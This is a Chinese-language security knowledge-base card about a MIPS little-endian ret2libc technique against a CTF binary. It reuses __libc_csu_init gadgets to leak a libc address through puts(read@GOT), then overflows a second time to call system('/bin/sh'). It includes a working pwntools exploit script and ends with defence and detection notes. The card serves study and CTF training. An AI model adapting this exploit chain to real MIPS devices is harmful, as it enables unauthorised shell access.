---
id: binary-pwn-rop-mips-ret2libc-csu-puts-got-two-stage
title: MIPS ret2libc：csu 式装载 gadget + move $t9,$s2 / move $a0,$s1 调用 gadget 调 puts(read@GOT) 泄 libc，返回 vuln 二次溢出 system("/bin/sh")
type: scenario
domain: binary
path: binary/pwn/rop
technique: mips-ret2libc-csu-load-call-gadget-puts-got-leak
tags:
- mips
- mipsel
- ret2libc
- rop
- got-leak
- gadget
- stack-overflow
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1015
  verified_at: '2026-12-09T23:15:06+08:00'
  notes: 已对照原文与图21/22/23/24/25/26核对：vuln中buf32/read 0x200溢出、装载段0x4006C8(lw ra/s3/s2/s1/s0+jr ra)、调用段0x4007A8(move t9,s2;move a0,s1;jalr t9)、puts(read@GOT)泄露与二次溢出system(/bin/sh)的gdb证据均与卡片一致。force核对：与ret2csu-libc-csu-init(0x4009C0/0x4009A0静态三参数lw t9,0(s0))、mips32-stack-frame-gadget-args(基础lw a0/t9万能gadget)、pivot-got-libpivot-ret2win(栈迁移)的gadget语义与链路均不同，dedup_review成立，独立成卡合理。原文未标受影响版本，无CVE
url: /docs/binary/pwn/rop/binary-pwn-rop-mips-ret2libc-csu-puts-got-two-stage/
draft: false
kb_aliases:
- MIPS ret2libc
- MIPS pwn2 ret2libc
- lw ra s3 s2 s1 s0 gadget
- move t9 s2 move a0 s1
- puts@plt 泄露 read@GOT
- MIPS 二次溢出 getshell
---

## 一句话结论

MIPS 栈溢出只能覆盖 `$ra` 时无法直接带参调用函数；本例复用 `__libc_csu_init` 风格的两段 gadget：第一段 `0x4006C8` 从栈批量装载 `$ra/$s3-$s0` 后 `jr $ra`，第二段 `0x4007A8` 用 `move $t9,$s2; move $a0,$s1; lw $ra,arg_24($sp); lw $fp,arg_20($sp); addiu $sp,0x28; jalr $t9` 把 `$s2` 当调用目标、`$s1` 当第一个参数；先跳 `puts@plt(read@GOT)` 泄露 libc，返回 `vuln` 获得第二次溢出，再用同一条链调 `system("/bin/sh")`。

## 原理

- **MIPS 调用约定**：前四个参数放在 `$a0-$a3`，覆盖栈上的 `$ra` 只能决定跳转目标，不能决定参数；要调用 `puts(ptr)` / `system(str)` 必须先有能写入 `$a0` 的原语。
- **装载段 gadget（0x4006C8）**：`lw $ra,0x1C+var_s10($sp); lw $s3,...; lw $s2,...; lw $s1,...; lw $s0,...; jr $ra; addiu $sp,0x30`。从栈上连续取 5 个 4 字节槽到 `$ra/$s3/$s2/$s1/$s0`，然后跳到 `$ra`；相当于「从栈恢复寄存器并转下一跳」。
- **调用段 gadget（0x4007A8）**：`move $t9,$s2; move $a0,$s1; lw $ra,arg_24($sp); lw $fp,arg_20($sp); addiu $sp,0x28; jalr $t9; nop`。把 `$s2` 复制到 `$t9` 作为间接调用目标，把 `$s1` 复制到 `$a0` 作为第一参数，再从调用者栈上取返回地址，`jalr $t9` 完成「带一个参数的调用」，调用返回后按 `$ra` 继续。
- **两阶段 ret2libc**：
  1. 第一段：`$s1 = read@GOT`（作为 `puts` 的参数）、`$s2 = puts@plt`（作为调用目标），调用 `puts(read@GOT)` 输出 `read` 的运行时地址，`libc_base = read_addr - libc.sym['read']`。
  2. 第二段：同一溢出点再次触发，`$s1 = /bin/sh` 地址、`$s2 = system` 地址，调用 `system("/bin/sh")`。
- **为什么能回到第二次溢出**：调用段 gadget 从栈上 `arg_24($sp)` 槽取返回地址；调试中该槽为 `vuln`，`puts` 返回后程序回到 `vuln` 重新执行 `read`，因此有第二次发送 payload 的机会（该槽内容依赖栈布局与启动方式，需按目标调试确认）。
- **可行性前提**：程序为 No PIE，`__libc_csu_init` 的两段尾代码未被优化掉；NX 可以开启，因为利用走 ret2libc 不需要栈可执行。

## 触发条件

- MIPS32（mipsel）用户态程序，存在可覆盖保存 `$ra` 的栈溢出，无 canary、无 PIE。
- 二进制保留 `__libc_csu_init` 风格的批量装载段与「搬参 + 间接调用」段（或等价的 `move $a0,$sX; jalr $sY` 组合）。
- 程序导入 `puts` 等可输出函数（有 PLT），且 GOT 中有已知库函数项（如 `read`）可泄露。
- 溢出函数可在调用返回后再次进入（`vuln` 地址固定），以便二次溢出。
- 提供或能匹配目标 libc（用于从泄露地址计算 `system` 与 `/bin/sh` 偏移）。

## 利用步骤

1. `checksec`/`file` 确认 mipsel、No PIE、No canary；NX 状态不影响 ret2libc。
2. 反汇编 `__libc_csu_init` 尾部，确认装载段（本例 0x4006C8）与调用段（本例 0x4007A8）的装载顺序与栈偏移；确认 `vuln` 地址与溢出偏移（本例 padding 36）。
3. 第一段 payload：`填充 + p32(装载段) + 对齐填充 + [s0 占位, s1=read@GOT, s2=puts@plt, s3=占位, 下一跳=调用段]`，布局严格按装载段的 `lw` 顺序排列。
4. 触发溢出，接收 `puts` 输出的 4 字节地址，计算 `libc_base`，得到 `system` 与 `/bin/sh` 地址。
5. 第二段 payload 同结构，把 `s1` 换成 `/bin/sh`、`s2` 换成 `system`，触发后拿到 shell。
6. 用 `gdb-multiarch` 在调用段 `jalr $t9` 处断下，确认 `$a0` 指向参数、`$t9` 指向目标函数。

## PoC

```python
from pwn import *
context(arch='mips', os='linux')

elf  = ELF('./pwn2')
libc = ELF('./lib/libc.so.0')
p = process(['qemu-mipsel', '-L', './', '-g', '6666', './pwn2'])

gadget1 = 0x4006C8   # lw ra,0x1C+var_s10(sp); lw s3..s0; jr ra; addiu sp,0x30
gadget2 = 0x4007A8   # move t9,s2; move a0,s1; lw ra,arg_24(sp); lw fp,arg_20(sp); addiu sp,0x28; jalr t9
vuln    = 0x4007C4

p.recvuntil("What's your name: "); p.send(b'a' * 8)
p.recvuntil("Hello!, aaaaaaaa")

# 第一段：puts(read@GOT)
pl  = b'a' * 36 + p32(gadget1) + b'a' * 0x1c
pl += p32(0)                  # s0 占位
pl += p32(elf.got['read'])    # s1 -> a0
pl += p32(elf.plt['puts'])    # s2 -> t9
pl += p32(1111)               # s3 占位
pl += p32(gadget2)            # 装载段的 ra
p.send(pl)

read_addr = u32(p.recv(8)[:4])
libc_base = read_addr - libc.sym['read']
binsh  = libc_base + next(libc.search(b'/bin/sh\x00'))
system = libc_base + libc.sym['system']

# 第二段：system("/bin/sh")
pl  = b'a' * 36 + p32(gadget1) + b'a' * 0x1c
pl += p32(0) + p32(binsh) + p32(system) + p32(1111) + p32(gadget2)
p.send(pl)
p.interactive()
```

注：装载顺序、`arg_24($sp)` 返回槽与 padding 均依赖具体二进制和 qemu 启动环境，需按目标重新确认；`p32` 按小端打包。

## 变体与关联

- 变体：`puts` 换成 `write`/`printf` 等可输出函数；泄露项换成任意 GOT（`read`/`puts`/`libc_start_main`）；调用段换成 `move $a0,$s0; jalr $s1` 等其它寄存器组合。
- 变体：没有可二次进入的 `vuln` 时，可在第一次调用后直接用 `system` 链（需要已知道 libc 或同进程内另找泄露点）。
- 关联：[[binary-pwn-rop-mips-ret2csu-libc-csu-init]]（同为 `__libc_csu_init` 复用，但该卡用 `lw $t9,0($s0)` 与 `$s3-$s5` 静态三参数调 ret2win，不做 GOT 泄露）；[[binary-pwn-rop-mips32-stack-frame-gadget-args]]（`lw $a0/$t9` 万能 gadget 的 MIPS ROP 基础）；[[binary-pwn-rop-mips-pivot-got-libpivot-ret2win]]（GOT 泄露 + 栈迁移到堆的另一条路径）；[[binary-pwn-rop-ret2csu-write-got-leak-ret2libc]]（x86 版 ret2csu 泄 GOT 二次溢出）。
- 差异点：本卡是 MIPS 下用「装载段 + 搬参调用段」两段 csu 风格 gadget 完成 `puts(read@GOT)` 泄露并回到 `vuln` 二次溢出的完整链，与上述卡的架构、gadget 语义与 PoC 均不同。

## 检测与防御

- 防御：开启 PIE/ASLR、canary 与 Full RELRO（GOT 只读）阻断固定地址利用与 GOT 泄露；strip 或优化掉可复用的 `__libc_csu_init` 尾段。
- 检测（分析侧）：ROP 链中出现「装载 5 个寄存器 + `move $t9,$s2; move $a0,$s1; jalr $t9`」组合、参数槽指向 GOT、返回槽指向溢出函数本身，是二次 ret2libc 的典型形态。
- 检测（运行时）：监控进程从 GOT 读出的库地址被作为参数传给输出函数、随后同一函数再次执行栈读取；CTF 外无通用运行时检测。
